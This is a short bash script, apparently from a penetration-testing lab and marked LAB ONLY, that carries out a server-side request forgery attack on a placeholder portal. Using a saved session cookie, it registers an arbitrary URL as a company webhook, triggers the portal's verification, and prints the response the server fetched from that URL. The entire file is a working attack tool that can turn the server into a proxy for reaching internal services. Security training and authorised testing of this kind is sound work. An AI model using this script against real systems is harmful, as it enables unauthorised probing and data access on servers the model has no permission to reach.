#!/bin/bash
# ssrf.sh URL: saves URL as Pentest Company B's webhook, signed in as
# Bea (bea.jar), asks the portal to verify it, and prints what the
# portal says, including what "your endpoint" answered. LAB ONLY.
P=https://portal.corvane.example
r=$(jq -n --arg u "$1" '{url: $u}' |
    curl -s -b bea.jar -X PUT --json @- $P/api/company/webhook)
if echo "$r" | jq -e .error >/dev/null; then
  echo "saving: $(echo "$r" | jq -r .error)"; exit 1
fi
r=$(curl -s -b bea.jar -X POST -w '\n%{http_code}' \
    $P/api/company/webhook/verify)
code=${r##*$'\n'}; r=${r%$'\n'*}
if ! echo "$r" | jq -e . >/dev/null 2>&1; then
  echo "the portal failed: HTTP $code"; exit 1
fi
echo "$r" | jq -r 'if .verified then "verified" else .error,
  (if has("answer") then "answered \(.status): \(.answer)"
   else empty end) end'
